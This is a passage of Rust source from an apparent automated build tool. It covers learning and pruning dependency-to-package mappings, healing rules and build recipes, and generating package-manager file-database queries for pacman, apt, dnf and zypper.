            list.truncate(MAX_PROFILE_STRATEGIES);
        }
        if self.healing_rules.len() > MAX_HEALING_RULES {
            self.healing_rules
                .sort_by_key(|rule| std::cmp::Reverse(rule.last_seen));
            self.healing_rules.truncate(MAX_HEALING_RULES);
        }
        self.prune_deps();
        self.prune_structure();
    }

    /// Bounds the structure blocks: newest packages and flags stay.
    fn prune_structure(&mut self) {
        const MAX_STRUCTURES: usize = 128;
        const MAX_PACKAGES: usize = 24;
        const MAX_FLAGS: usize = 24;
        for entry in self.structure.values_mut() {
            entry.packages.truncate(MAX_PACKAGES);
            entry
                .flag_fixes
                .sort_by_key(|fix| std::cmp::Reverse(fix.last_seen));
            entry.flag_fixes.truncate(MAX_FLAGS);
        }
        if self.structure.len() > MAX_STRUCTURES {
            let mut keys: Vec<(u64, String)> = self
                .structure
                .iter()
                .map(|(key, entry)| (entry.last_seen, key.clone()))
                .collect();
            keys.sort();
            let excess = self.structure.len() - MAX_STRUCTURES;
            for (_, key) in keys.into_iter().take(excess) {
                self.structure.remove(&key);
            }
        }
    }

    fn prune_deps(&mut self) {
        if self.deps.len() <= MAX_DEP_ENTRIES {
            return;
        }
        let mut keys: Vec<(String, u64)> = self
            .deps
            .iter()
            .map(|(key, entry)| (key.clone(), entry.last_seen))
            .collect();
        keys.sort_by(|a, b| a.1.cmp(&b.1).then_with(|| a.0.cmp(&b.0)));
        let remove = self.deps.len() - MAX_DEP_ENTRIES;
        for (key, _) in keys.into_iter().take(remove) {
            self.deps.remove(&key);
        }
    }

    fn tracks_key(&self, key: &str) -> bool {
        if let Some(rest) = key.strip_prefix("packages:") {
            return self.learned.contains_key(rest);
        }
        if let Some(rest) = key.strip_prefix("negative:") {
            return self.negative_cache.iter().any(|item| item == rest);
        }
        if let Some(rest) = key.strip_prefix("fixes:") {
            return self.build_fixes.contains_key(rest);
        }
        if let Some(rest) = key.strip_prefix("profiles:") {
            return self.repo_profiles.contains_key(rest);
        }
        if let Some(rest) = key.strip_prefix("recipes:") {
            return self.build_recipes.contains_key(rest);
        }
        false
    }

    fn touch(&mut self, key: String) {
        self.last_used.insert(key, now_secs());
    }

    /// Check the learned entries first, then the bundled base.
    #[allow(dead_code)]
    pub fn get(&mut self, family: &str, name: &str) -> Option<String> {
        let key = format!("{}:{}", family, name);
        if let Some(value) = self.learned.get(&key).cloned() {
            self.touch(format!("packages:{}", key));
            return Some(value);
        }
        self.defaults.get(&key).cloned()
    }

    #[allow(dead_code)]
    pub fn learn(&mut self, family: &str, name: &str, package: &str) {
        let key = format!("{}:{}", family, name);
        if self.learned.get(&key).map(String::as_str) == Some(package) {
            self.touch(format!("packages:{}", key));
            return;
        }
        self.learned.insert(key.clone(), package.to_string());
        self.cleared_learned.remove(&key);
        self.negative_cache.retain(|item| item != package);
        self.touch(format!("packages:{}", key));
        self.save();
    }

    /// Looks up the best known mapping for a dependency.
    pub fn lookup_dependency(
        &mut self,
        family: &str,
        dep: &MissingDep,
    ) -> Option<DependencyLearning> {
        let key = dependency_key(family, dep);
        if let Some(entry) = self.deps.get_mut(&key) {
            if entry.score <= MIN_DEP_SCORE {
                return None;
            }
            entry.last_seen = now_secs();
            return Some(entry.clone());
        }
        let legacy = legacy_dependency_key(family, dep);
        if let Some(entry) = self.deps.get(&legacy) {
            return Some(entry.clone());
        }
        // Bundled knowledge base.
        for name in [
            dep.raw_name().to_string(),
            dep.raw_name().to_ascii_lowercase(),
            dep.search_term(),
        ] {
            let defaults_key = format!("{}:{}", family, name);
            if let Some(package) = self.defaults.get(&defaults_key) {
                return Some(DependencyLearning {
                    package: package.clone(),
                    verified: true,
                    evidence: "default".to_string(),
                    score: 1,
                    last_seen: now_secs(),
                });
            }
        }
        // Old flat mapping.
        let old_key = format!("{}:{}", family, dep.raw_name());
        self.learned
            .get(&old_key)
            .map(|package| DependencyLearning {
                package: package.clone(),
                verified: false,
                evidence: "legacy".to_string(),
                score: 0,
                last_seen: now_secs(),
            })
    }

    /// Learns a mapping only after successful verification.
    pub fn learn_dependency(
        &mut self,
        family: &str,
        dep: &MissingDep,
        package: &str,
        verified: bool,
        evidence: &str,
    ) {
        let key = dependency_key(family, dep);
        let now = now_secs();
        self.dirty_deps.insert(key.clone());
        match self.deps.get_mut(&key) {
            Some(entry) if entry.package == package => {
                // A re-verified mapping starts again at 1, even if it was
                // downgraded before.
                entry.score = (entry.score.max(0) + 1).min(MAX_DEP_SCORE);
                entry.verified |= verified;
                if verified && !evidence.is_empty() {
                    entry.evidence = evidence.to_string();
                }
                entry.last_seen = now;
            }
            _ => {
                self.deps.insert(
                    key,
                    DependencyLearning {
                        package: package.to_string(),
                        verified,
                        evidence: evidence.to_string(),
                        score: 1,
                        last_seen: now,
                    },
                );
            }
        }
        // No longer write a flat legacy mapping: the kind key is unambiguous,
        // and the migration of old entries stays readable.
        self.negative_cache.retain(|item| item != package);
        self.save();
    }

    /// Downgrades a mapping that does not provide the missing dependency.
    pub fn penalize_dependency(&mut self, family: &str, dep: &MissingDep, package: &str) {
        let key = dependency_key(family, dep);
        self.dirty_deps.insert(key.clone());
        {
            let entry = self
                .deps
                .entry(key.clone())
                .or_insert_with(|| DependencyLearning {
                    package: package.to_string(),
                    ..DependencyLearning::default()
                });
            if entry.package == package {
                entry.score = (entry.score - 1).max(MIN_DEP_SCORE);
                entry.verified = false;
                entry.last_seen = now_secs();
            }
        }
        self.cleared_deps.insert(key);
        let legacy = format!("{}:{}", family, dep.raw_name());
        if self.learned.get(&legacy).map(String::as_str) == Some(package) {
            self.learned.remove(&legacy);
            self.cleared_learned.insert(legacy);
        }
        self.save();
    }

    /// Readable list of the learned dependency mappings.
    pub fn explained_dependencies(&self) -> Vec<String> {
        let mut lines: Vec<String> = self
            .deps
            .iter()
            .map(|(key, entry)| {
                format!(
                    "{} -> {} | verified={} score={} evidence={}",
                    printable(key),
                    printable(&entry.package),
                    entry.verified,
                    entry.score,
                    printable(&entry.evidence)
                )
            })
            .collect();
        lines.sort();
        lines
    }

    /// Remembers package names that were not installable in this distribution
    /// family. The name alone is not enough: `libfoo-devel` exists on openSUSE,
    /// on Fedora it is called `foo-devel`.
    pub fn learn_negative(&mut self, family: &str, package: &str) {
        let key = negative_key(family, package);
        if package.is_empty() || self.negative_cache.iter().any(|p| p == &key) {
            return;
        }
        self.negative_cache.push(key.clone());
        self.touch(format!("negative:{}", key));
        self.save();
    }

    pub fn is_negative(&self, family: &str, package: &str) -> bool {
        let key = negative_key(family, package);
        self.negative_cache.iter().any(|p| p == &key)
    }

    /// Remembers a general build fix (for example `cstdint`, `cmake_policy`).
    pub fn learn_build_fix(&mut self, key: &str, value: &str) -> bool {
        if self.build_fixes.get(key).map(String::as_str) == Some(value) {
            self.touch(format!("fixes:{}", key));
            return false;
        }
        self.build_fixes.insert(key.to_string(), value.to_string());
        self.touch(format!("fixes:{}", key));
        self.save();
        true
    }

    pub fn build_fix(&self, key: &str) -> Option<String> {
        self.build_fixes.get(key).cloned()
    }

    /// Remembers the packages a project with this structure verified.
    pub fn learn_structure_packages(&mut self, key: &str, packages: &[String]) {
        let entry = self.structure.entry(key.to_string()).or_default();
        let mut changed = false;
        for package in packages {
            if !valid_package_name(package) {
                continue;
            }
            if !entry.packages.contains(package) {
                entry.packages.push(package.clone());
                changed = true;
            }
        }
        if !changed {
            return;
        }
        entry.last_seen = now_secs();
        self.touch(format!("structure:{}", key));
        self.save();
    }

    /// Packages verified earlier for one raw structure key. The build uses
    /// [`Self::structure_packages_for_keys`], which also checks the tracks.
    #[allow(dead_code)]
    pub fn structure_packages(&self, key: &str) -> Vec<String> {
        self.structure
            .get(key)
            .map(|entry| entry.packages.clone())
            .unwrap_or_default()
    }

    /// Packages verified for a compatible structure and track composition.
    /// `track_keys` holds every subset of the current project's tracks, most
    /// specific first, so a block learned with a web frontend never reaches a
    /// project without one.
    pub fn structure_packages_for_keys(&self, key: &str, track_keys: &[String]) -> Vec<String> {
        let mut packages: Vec<String> = Vec::new();
        for track in track_keys {
            let composite = format!("{key}|tracks:{track}");
            let Some(entry) = self.structure.get(&composite) else {
                continue;
            };
            for package in &entry.packages {
                if !packages.contains(package) {
                    packages.push(package.clone());
                }
            }
        }
        packages
    }

    /// Remembers that `flag` healed `pattern` for this structure.
    pub fn learn_structure_flag(&mut self, key: &str, pattern: &str, flag: &str) {
        let pattern = pattern.trim().to_ascii_lowercase();
        let flag = flag.trim();
        if pattern.is_empty() || flag.is_empty() {
            return;
        }
        let entry = self.structure.entry(key.to_string()).or_default();
        match entry
            .flag_fixes
            .iter_mut()
            .find(|fix| fix.pattern == pattern && fix.flag == flag)
        {
            Some(fix) => {
                fix.verified = true;
                fix.last_seen = now_secs();
            }
            None => entry.flag_fixes.push(FlagFix {
                pattern,
                flag: flag.to_string(),
                verified: true,
                last_seen: now_secs(),
            }),
        }
        self.touch(format!("structure:{}", key));
        self.save();
    }

    /// Verified flags for the given fix keys (for example `cmake_policy`).
    pub fn structure_flags_for_keys(&self, key: &str, keys: &[String]) -> Vec<(String, String)> {
        self.structure
            .get(key)
            .map(|entry| {
                entry
                    .flag_fixes
                    .iter()
                    .filter(|fix| fix.verified && keys.iter().any(|key| key == &fix.pattern))
                    .map(|fix| (fix.pattern.clone(), fix.flag.clone()))
                    .collect()
            })
            .unwrap_or_default()
    }

    /// Every rule that fits this build system and output, in priority order:
    /// verified rules learned earlier (newest first), then the built-in
    /// hypotheses in file order. A caller that already tried one rule takes the
    /// next entry, so a second hypothesis still gets its turn.
    pub fn healing_rules_for(&self, build_system: &str, output: &str) -> Vec<HealingRule> {
        let mut rules: Vec<HealingRule> = self
            .healing_rules
            .iter()
            .rev()
            .filter(|rule| rule.verified && rule.applicable(build_system, output))
            .cloned()
            .collect();
        rules.extend(
            base_healing_rules()
                .iter()
                .filter(|rule| rule.applicable(build_system, output))
                .cloned(),
        );
        rules
    }

    /// Remembers a hypothesis that carried the build past its error.
    pub fn learn_healing_rule(
        &mut self,
        pattern: &str,
        action: &HealingAction,
        build_systems: &[String],
    ) -> bool {
        let pattern = pattern.trim();
        if pattern.is_empty() || pattern.len() > 400 {
            return false;
        }
        if self
            .healing_rules
            .iter()
            .any(|rule| rule.pattern == pattern && &rule.action == action)
        {
            return false;
        }
        self.healing_rules.push(HealingRule {
            pattern: pattern.to_string(),
            build_systems: build_systems.to_vec(),
            action: action.clone(),
            verified: true,
            last_seen: now_secs(),
        });
        if self.healing_rules.len() > MAX_HEALING_RULES {
            self.healing_rules.remove(0);
        }
        self.save();
        true
    }

    /// Serialise the generic knowledge for sharing. Repository hashes, URLs and
    /// local paths never leave the machine because they are not part of it.
    pub fn export_portable_rules(&self) -> Result<String, String> {
        let portable = PortableRules {
            schema: PORTABLE_SCHEMA.to_string(),
            version: PORTABLE_VERSION,
            packages: self.learned.clone(),
            healing_rules: self
                .healing_rules
                .iter()
                .filter(|rule| rule.verified)
                .cloned()
                .collect(),
            structure: self.structure.clone(),
        };
        serde_json::to_string_pretty(&portable).map_err(|error| error.to_string())
    }

    /// Merge a portable rule file. Every entry is validated; unsafe values,
    /// URLs and unknown commands are rejected instead of trusted.
    pub fn import_portable_rules(&mut self, text: &str) -> Result<ImportSummary, String> {
        let portable: PortableRules =
            serde_json::from_str(text).map_err(|error| format!("invalid rule file: {error}"))?;
        if portable.schema != PORTABLE_SCHEMA {
            return Err(format!("unsupported rule file: {}", portable.schema));
        }
        if portable.version > PORTABLE_VERSION {
            return Err(format!(
                "rule file version {} is newer than {}",
                portable.version, PORTABLE_VERSION
            ));
        }
        let mut summary = ImportSummary::default();
        for (key, package) in portable.packages {
            if !portable_key_ok(&key) || !valid_package_name(&package) {
                summary.rejected += 1;
                continue;
            }
            if self.learned.contains_key(&key) {
                summary.skipped_existing += 1;
                continue;
            }
            self.learned.insert(key, package);
            summary.imported += 1;
        }
        for rule in portable.healing_rules {
            // A shared file may only carry rules the sender verified; importing
            // must never promote an unverified rule over the built-in ones.
            if !portable_healing_rule_ok(&rule) || !rule.verified {
                summary.rejected += 1;
                continue;
            }
            if self
                .healing_rules
                .iter()
                .any(|known| known.pattern == rule.pattern && known.action == rule.action)
            {
                summary.skipped_existing += 1;
                continue;
            }
            let mut rule = rule;
            rule.last_seen = now_secs();
            self.healing_rules.push(rule);
            summary.imported += 1;
        }
        for (key, block) in portable.structure {
            if !portable_structure_ok(&key, &block) {
                summary.rejected += 1;
                continue;
            }
            let entry = self.structure.entry(key).or_default();
            let mut added = false;
            for package in block.packages {
                if !entry.packages.contains(&package) {
                    entry.packages.push(package);
                    added = true;
                }
            }
            for fix in block.flag_fixes {
                if !fix.verified {
                    continue;
                }
                if !entry
                    .flag_fixes
                    .iter()
                    .any(|known| known.pattern == fix.pattern && known.flag == fix.flag)
                {
                    entry.flag_fixes.push(fix);
                    added = true;
                }
            }
            // Never accept a future timestamp from a shared file: it would pin
            // the block in the LRU and evict the user's own learnings first.
            entry.last_seen = now_secs().max(entry.last_seen);
            if added {
                summary.imported += 1;
            } else {
                summary.skipped_existing += 1;
            }
        }
        if summary.imported > 0 {
            self.save();
        }
        Ok(summary)
    }

    /// Verified flags whose error pattern occurs in the build output.
    pub fn structure_flags_for(&self, key: &str, output: &str) -> Vec<(String, String)> {
        let lower = output.to_ascii_lowercase();
        self.structure
            .get(key)
            .map(|entry| {
                entry
                    .flag_fixes
                    .iter()
                    .filter(|fix| {
                        fix.verified && !fix.pattern.is_empty() && lower.contains(&fix.pattern)
                    })
                    .map(|fix| (fix.pattern.clone(), fix.flag.clone()))
                    .collect()
            })
            .unwrap_or_default()
    }

    /// Remembers that a strategy produced only an incomplete package for this
    /// repository. The repository name is never stored in plain text.
    pub fn mark_incomplete_strategy(&mut self, url: &str, strategy: &str) {
        let key = repo_profile_key(url);
        let list = self.repo_profiles.entry(key.clone()).or_default();
        if !list.iter().any(|entry| entry == strategy) {
            list.push(strategy.to_string());
            self.cleared_profiles.remove(&key);
            self.touch(format!("profiles:{}", key));
            self.save();
        }
    }

    #[allow(dead_code)]
    pub fn has_incomplete_default(&self, url: &str) -> bool {
        self.is_incomplete_strategy(url, "Default")
    }

    pub fn is_incomplete_strategy(&self, url: &str, strategy: &str) -> bool {
        self.repo_profiles
            .get(&repo_profile_key(url))
            .map(|list| list.iter().any(|entry| entry == strategy))
            .unwrap_or(false)
    }

    #[allow(dead_code)]
    pub fn incomplete_strategies(&self, url: &str) -> Vec<String> {
        self.repo_profiles
            .get(&repo_profile_key(url))
            .cloned()
            .unwrap_or_default()
    }

    /// Stores a successful build method exactly and based on structure.
    pub fn record_build_recipe(&mut self, url: &str, mut recipe: BuildRecipe) {
        // Package names are distribution-specific: a recipe applies only to
        // exactly the family it was learned for.
        let repo_key = format!("repo:{}:{}", repo_hash(url), recipe.family);
        // Both generic keys carry the exact track composition. The plain
        // primary key is never written with the packages of a richer project;
        // a leaner project only ever reads the subsets it really has.
        let signature_key = signature_recipe_key(&recipe.signature, &recipe.tracks, &recipe.family);
        let track_key = track_recipe_key(&recipe.tracks, &recipe.family);
        recipe.verified = true;
        recipe.recipe_schema_version = RECIPE_SCHEMA_VERSION;
        // Only the repository-specific recipe may carry Cargo features; a
        // generic recipe must never leak them into another project.
        let mut generic = recipe.clone();
        generic.cargo_features.clear();
        let changed = self.build_recipes.get(&repo_key) != Some(&recipe)
            || self.build_recipes.get(&signature_key) != Some(&generic);
        self.build_recipes.insert(repo_key.clone(), recipe.clone());
        self.build_recipes
            .insert(signature_key.clone(), generic.clone());
        if let Some(track_key) = track_key {
            if track_key != signature_key {
                self.build_recipes
                    .insert(track_key.clone(), generic.clone());
                self.dirty_recipes.insert(track_key.clone());
                self.touch(format!("recipes:{}", track_key));
            }
        }
        self.dirty_recipes.insert(repo_key.clone());
        self.dirty_recipes.insert(signature_key.clone());
        self.touch(format!("recipes:{}", repo_key));
        self.touch(format!("recipes:{}", signature_key));
        if changed {
            self.save();
        }
    }

    /// Discards all incomplete markers of a repository. Needed when truly every
    /// strategy is marked: then a new attempt with the current state is better
    /// than aborting without a single build.
    pub fn clear_incomplete_strategies(&mut self, url: &str) {
        let key = repo_profile_key(url);
        if self.repo_profiles.remove(&key).is_some() {
            self.cleared_profiles.insert(key);
            self.save();
        }
    }

    /// Removes a strategy that was earlier marked as incomplete.
    pub fn clear_incomplete_strategy(&mut self, url: &str, strategy: &str) {
        let key = repo_profile_key(url);
        let changed = self.repo_profiles.get_mut(&key).is_some_and(|list| {
            let before = list.len();
            list.retain(|entry| entry != strategy);
            list.len() != before
        });
        if changed {
            self.cleared_profiles.insert(key);
            self.save();
        }
    }

    /// Remembers freshly learned packages per repository so that they can be
    /// installed in the initial setup on the next run.
    pub fn record_repo_packages(
        &mut self,
        url: &str,
        signature: &str,
        family: &str,
        packages: &[String],
    ) {
        let key = format!("repo:{}:{}", repo_hash(url), family);
        let verified = self
            .build_recipes
            .get(&key)
            .map(|recipe| recipe.verified)
            .unwrap_or(false);
        let mut recipe = self
            .build_recipes
            .get(&key)
            .cloned()
            .unwrap_or_else(|| BuildRecipe {
                signature: signature.to_string(),
                family: family.to_string(),
                recipe_schema_version: RECIPE_SCHEMA_VERSION,
                ..BuildRecipe::default()
            });
        recipe.packages = packages.to_vec();
        recipe.verified = verified;
        self.build_recipes.insert(key.clone(), recipe);
        self.dirty_recipes.insert(key.clone());
        self.touch(format!("recipes:{}", key));
        self.save();
    }

    /// First the exact repo hit, then the generic structure signature, then
    /// the track keys (combined first, plain primary last). Only recipes that
    /// the current engine schema wrote are reused.
    pub fn apply_learned_recipe(
        &self,
        url: &str,
        signature: &str,
        family: &str,
        track_keys: &[String],
    ) -> Option<(BuildRecipe, bool)> {
        recipe_key_chain(url, signature, family, track_keys)
            .into_iter()
            .enumerate()
            .find_map(|(index, key)| {
                self.build_recipes
                    .get(&key)
                    .filter(|recipe| {
                        recipe.verified
                            && recipe.recipe_schema_version == RECIPE_SCHEMA_VERSION
                            && recipe_tracks_allowed(&recipe.tracks, track_keys)
                    })
                    .cloned()
                    .map(|recipe| (recipe, index == 0))
            })
    }

    /// Matching recipes that an older engine wrote. They are ignored by
    /// [`apply_learned_recipe`] until the next successful build replaces them;
    /// the caller logs them so the refresh is visible.
    pub fn outdated_recipe_keys(
        &self,
        url: &str,
        signature: &str,
        family: &str,
        track_keys: &[String],
    ) -> Vec<String> {
        recipe_key_chain(url, signature, family, track_keys)
            .into_iter()
            .filter(|key| {
                self.build_recipes.get(key).is_some_and(|recipe| {
                    recipe.verified
                        && recipe.recipe_schema_version != RECIPE_SCHEMA_VERSION
                        && recipe_tracks_allowed(&recipe.tracks, track_keys)
                })
            })
            .collect()
    }

    pub fn build_recipe_count(&self) -> usize {
        self.build_recipes
            .iter()
            .filter(|(key, _)| key.starts_with("sig:"))
            .count()
    }

    pub fn repo_profile_count(&self) -> usize {
        self.repo_profiles.values().map(Vec::len).sum()
    }

    pub fn learned_rule_count(&self) -> usize {
        self.deps.len()
            + self.learned.len()
            + self.negative_cache.len()
            + self.build_fixes.len()
            + self.repo_profile_count()
            + self.build_recipe_count()
            + self.healing_rules.len()
            + self.structure.len()
    }
}

fn now_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|elapsed| elapsed.as_secs())
        .unwrap_or(0)
}

fn lock_path_for(path: &Path) -> PathBuf {
    path.with_extension("json.lock")
}

fn temp_path_for(path: &Path) -> PathBuf {
    // A unique name plus `create_new` below: a pre-created symlink can never
    // redirect the write to another file.
    let stamp = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos();
    path.with_extension(format!("json.tmp.{}.{stamp}", std::process::id()))
}

/// Simple cross-process lock via a lock file. It is best-effort only: if
/// locking fails, the state is still merged and written atomically so that no
/// learning is lost.
struct FileLock {
    path: PathBuf,
}

impl FileLock {
    fn acquire(path: &Path) -> Option<Self> {
        let deadline = Instant::now() + Duration::from_secs(2);
        loop {
            match OpenOptions::new().write(true).create_new(true).open(path) {
                Ok(_) => {
                    return Some(Self {
                        path: path.to_path_buf(),
                    })
                }
                Err(error) if error.kind() == ErrorKind::AlreadyExists => {
                    // A lock path that cannot be removed (a directory, an
                    // immutable file) must not spin here forever.
                    if is_stale_lock(path) && fs::remove_file(path).is_ok() {
                        continue;
                    }
                    if Instant::now() >= deadline {
                        return None;
                    }
                    std::thread::sleep(Duration::from_millis(25));
                }
                Err(_) => return None,
            }
        }
    }
}

impl Drop for FileLock {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.path);
    }
}

fn is_stale_lock(path: &Path) -> bool {
    fs::metadata(path)
        .and_then(|metadata| metadata.modified())
        .ok()
        .and_then(|modified| modified.elapsed().ok())
        .map(|age| age > Duration::from_secs(10))
        .unwrap_or(false)
}

fn prune_map<V>(
    map: &mut HashMap<String, V>,
    prefix: &str,
    limit: usize,
    last_used: &HashMap<String, u64>,
) {
    if map.len() <= limit {
        return;
    }
    let mut keys: Vec<String> = map.keys().cloned().collect();
    keys.sort_by(|a, b| {
        let stamp = |key: &str| {
            last_used
                .get(&format!("{}:{}", prefix, key))
                .copied()
                .unwrap_or(0)
        };
        stamp(a).cmp(&stamp(b)).then_with(|| a.cmp(b))
    });
    for key in keys.into_iter().take(map.len() - limit) {
        map.remove(&key);
    }
}

fn prune_negative(list: &mut Vec<String>, limit: usize, last_used: &HashMap<String, u64>) {
    if list.len() <= limit {
        return;
    }
    let stamp = |package: &str| {
        last_used
            .get(&format!("negative:{}", package))
            .copied()
            .unwrap_or(0)
    };
    let mut order: Vec<usize> = (0..list.len()).collect();
    order.sort_by(|&a, &b| {
        stamp(&list[a])
            .cmp(&stamp(&list[b]))
            .then_with(|| list[a].cmp(&list[b]))
    });
    let mut drop_flags = vec![false; list.len()];
    for index in order.into_iter().take(list.len() - limit) {
        drop_flags[index] = true;
    }
    let mut index = 0;
    list.retain(|_| {
        let keep = !drop_flags[index];
        index += 1;
        keep
    });
}

/// Candidates of search cascade stage 1: the lowercase name and the usual
/// dev package suffixes of the distribution.
pub fn candidate_names(dep: &MissingDep, package_manager: &str) -> Vec<String> {
    if dep.is_finder_broken() {
        return Vec::new();
    }
    let base = dep.search_term().to_lowercase();
    let mut names = Vec::new();
    if let MissingDep::Tool(_) = dep {
        if let Some(mapped) = distro_package_name(&base, package_manager) {
            names.push(mapped.to_string());
        }
        names.push(base);
        return names;
    }
    if let Some(mapped) = distro_package_name(&base, package_manager) {
        names.push(mapped.to_string());
    }
    names.push(base.clone());
    match package_manager {
        "apt" => {
            names.push(format!("lib{}-dev", base));
            names.push(format!("{}-dev", base));
            names.push(format!("lib{}", base));
        }
        "dnf" | "zypper" => {
            names.push(format!("{}-devel", base));
            names.push(format!("lib{}-devel", base));
        }
        // Do not create a double "lib" when the pkg-config name already begins
        // that way (libavformat -> not liblibavformat).
        "pacman" if base.starts_with("lib") => {}
        "pacman" => names.push(format!("lib{}", base)),
        _ => {}
    }
    let mut unique: Vec<String> = Vec::new();
    for name in names {
        if !name.is_empty() && !unique.contains(&name) {
            unique.push(name);
        }
    }
    unique
}

/// Stage 2 and 3: targeted search for CMake configuration files,
/// `.pc` files and headers in the container's package database.
fn safe_tool_name(tool: &str) -> Option<String> {
    let name = tool.trim();
    if name.is_empty()
        || !name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_+.".contains(c))
    {
        return None;
    }
    Some(name.to_string())
}

/// Ask the package manager file database for the binary of a missing tool.
pub fn tool_file_database_commands(package_manager: &str, tool: &str) -> Vec<String> {
    let Some(name) = safe_tool_name(tool) else {
        return Vec::new();
    };
    let path = format!("/usr/bin/{name}");
    match package_manager {
        "pacman" => vec![
            "pacman -Fy --noconfirm".to_string(),
            format!("pacman -Fq '{path}'"),
        ],
        "apt" => vec![format!("apt-file search '{path}'")],
        "dnf" => vec![format!("dnf provides '{path}'")],
        "zypper" => vec![format!("zypper se --provides '{path}'")],
        _ => Vec::new(),
    }
}

/// Parses the package names from the file database output.
pub fn packages_from_file_database(output: &str, tool: &str) -> Vec<String> {
    if safe_tool_name(tool).is_none() {
        return Vec::new();
    }
    let mut packages: Vec<String> = Vec::new();
    for line in output.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let candidate = if let Some((_, rest)) = line.split_once("is owned by ") {
            // `usr/bin/tool is owned by package 1.0-1`
            rest.split_whitespace().next().unwrap_or("").to_string()
        } else {
            let first = line.split_whitespace().next().unwrap_or("");
            if looks_like_path(first) {
                // Path line under a `pacman -F` hit.
                continue;
            }
            // `extra/ffmpeg 2:9.1-1` -> cut off path/repository.
            first.to_string()
        };
        let candidate = candidate.rsplit('/').next().unwrap_or(&candidate);
        let candidate = candidate.trim().to_ascii_lowercase();
        if valid_package_name(&candidate) && !packages.contains(&candidate) {
            packages.push(candidate);
        }
    }
    packages
}

/// Package names from a file database output. A file hit is already exact;
/// the package name therefore does not have to be checked against the search
/// term again. `apt-file` names, for example, `libgstreamer1.0-dev` for
/// `gstreamer-1.0.pc`, even though the spelling differs.
pub fn file_database_packages(output: &str, package_manager: &str, term: &str) -> Vec<String> {
    if package_manager == "pacman" {
        return packages_from_file_database(output, term);
    }
    let mut packages: Vec<String> = Vec::new();
    for line in output.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let name = match package_manager {
            "apt" => {
                let (package, path) = line.split_once(':').unwrap_or((line, ""));
                let path = path.trim();
                // `apt-file search` is a substring match: searching
                // `/usr/bin/build` also returns `/usr/bin/build-astrometry-index`.
                // An executable in a bin directory must match the term exactly.
                if path.contains("/bin/") {
                    let base = path.rsplit('/').next().unwrap_or("");
                    if !base.eq_ignore_ascii_case(term) {
                        continue;
                    }
                }
                package.to_string()
            }
            "dnf" => dnf_package_name(line).unwrap_or_default(),
            "zypper" => zypper_package_name(line).unwrap_or_default(),
            _ => continue,
        };
        let name = name.trim().to_ascii_lowercase();
        if valid_package_name(&name) && !packages.contains(&name) {
            packages.push(name);
        }
    }
    packages
}

/// Recognizes file paths in package manager output (for example the path line
/// under a `pacman -Fx` hit).
fn looks_like_path(token: &str) -> bool {
    let first = token.split('/').next().unwrap_or(token);
    matches!(
        first,
        "usr"
            | "etc"
            | "opt"
            | "var"
            | "lib"
            | "lib64"
            | "bin"
            | "sbin"
            | "boot"
            | "dev"
            | "proc"
            | "sys"
            | "run"
            | "home"
            | "root"
            | "tmp"
    )
}

pub fn probe_commands(package_manager: &str, dep: &MissingDep) -> Vec<String> {
    // A tool has a fixed path. An unanchored search for `bin/<name>` also
    // finds `/usr/lib/llvm20/bin/<name>` and then installs the wrong package;
    // the exact path `/usr/bin/<name>` hits only the package that really puts
    // the tool into PATH.
    if let MissingDep::Tool(tool) = dep {
        if safe_tool_name(tool).is_none() {
            return Vec::new();
        }
        let name = tool.to_ascii_lowercase();
        return match package_manager {
            "pacman" => vec![format!("pacman -F 'usr/bin/{name}'")],
            "apt" => vec![format!("apt-file search 'usr/bin/{name}'")],
            "dnf" => vec![format!("dnf provides '/usr/bin/{name}'")],
            "zypper" => vec![format!(
                "zypper search --provides --match-exact '/usr/bin/{name}'"
            )],
            _ => Vec::new(),
        };
    }
    let mut files: Vec<(String, bool)> = Vec::new();
    match dep {
        MissingDep::CMakeModule(module) => {
            files.push((format!("{}Config.cmake", module), false));
            files.push((format!("{}-config.cmake", module.to_lowercase()), false));
            // Project messages like "Could not find libfoo!" often mean the
            // library, not a real CMake file. Then the file database finds the
            // matching development package via `libfoo.so`.
            let lower = module.to_ascii_lowercase();
            if lower.starts_with("lib") && lower.len() > 3 {
                files.push((format!("{}.so", lower), false));
            }
            // Many projects ship their own Find<Name>.cmake; the distribution
            // then provides only the library (for example libopenvdb.so without
            // OpenVDBConfig.cmake).
            files.push((format!("lib{}.so", lower), false));
        }
        MissingDep::Header(header) => {
            files.push((
                header.rsplit('/').next().unwrap_or(header).to_string(),
                true,
            ));
        }
        MissingDep::PkgConfig(pkg) => files.push((format!("{}.pc", pkg.to_lowercase()), false)),
        MissingDep::Tool(_) => {}
        MissingDep::Library(lib) => {
            let name = lib.trim_start_matches("lib").to_lowercase();
            files.push((format!("lib{}.so", name), false));
        }
        MissingDep::FinderBroken(_) => {}
    }
    files.retain(|(file, _)| {
        !file.is_empty()
            && file
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-_+./".contains(c))
    });
    files
        .into_iter()
        .map(|(file, is_header)| match package_manager {
            // `-Fx` = exact string, no regex - prevents false hits.
            "pacman" => {
                if is_header {
                    format!("pacman -Fx '/{}'", file)
                } else {
                    format!("pacman -Fx '{}'", file)
                }
            }
            "apt" => {
                if is_header {
                    format!("apt-file search '/{}'", file)
                } else {
                    format!("apt-file search '{}'", file)
                }
            }
            "dnf" => {
                if is_header {
                    format!("dnf provides '*/{}'", file)
                } else {
                    format!("dnf provides '*{}'", file)
                }
            }
            "zypper" => {
                if is_header {
                    format!("zypper search --provides --match-exact '{}'", file)
                } else {
                    format!("zypper search --provides '{}'", file)
                }
            }
            _ => String::new(),
        })
        .filter(|command| !command.is_empty())
        .collect()
}

/// A package name may contain only letters, digits, `-`, `_`, `+` and `.`
/// and must never start with a hyphen. Everything else is discarded before it
/// is passed to pacman/apt/dnf.
pub fn valid_package_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_+.".contains(c))
}

/// Detects transient network errors (for example HTTP 5xx during a dependency
/// download). Such errors justify retrying the same strategy.
pub fn is_transient_network_error(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    let patterns = [
        "http/2 500",
        "http/2 502",
        "http/2 503",
        "http/2 504",
        "http/1.1 500",
        "http/1.1 502",
        "http/1.1 503",
        "http/1.1 504",
        "could not resolve host",
